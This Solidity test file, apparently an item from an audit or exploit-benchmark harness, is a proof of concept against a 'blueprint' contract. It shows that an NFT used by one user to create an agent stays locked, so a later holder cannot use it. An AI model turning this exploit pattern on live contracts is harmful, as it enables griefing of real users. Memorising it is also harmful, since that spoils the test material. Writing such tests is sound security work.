// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L10_r1 is ExhibitHarness {
    address constant ALICE = address(0x1111);
    address constant BOB = address(0x2222);

    function exploit() internal override {
        _victim(BOB);
        _attacker(ALICE);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(ALICE, 123);
        nft.mint(BOB, 456);

        // Probe before: Bob creates agent with fresh token 456
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(1)), "proposal", address(0), "url", uint256(456)
        );
        vm.prank(BOB);
        bool okBefore = _probe("bobCreateAgent", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attacker Alice creates agent with token 123, locking it
        vm.prank(ALICE);
        bytes32 reqA = blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposalA", address(0), "urlA", 123);

        // Complete project lifecycle
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(bytes32(uint256(2)), reqA);
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(bytes32(uint256(2)), reqA, "proof");
        vm.prank(ALICE);
        blueprint.upgradeProject(bytes32(uint256(2)));

        // Transfer NFT 123 to Bob
        nft.mint(BOB, 123);

        // Probe after: Bob tries token 123, should revert
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(3)), "proposalB", address(0), "urlB", uint256(123)
        );
        vm.prank(BOB);
        bool okAfter = _probe("bobCreateAgent", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");
    }
}
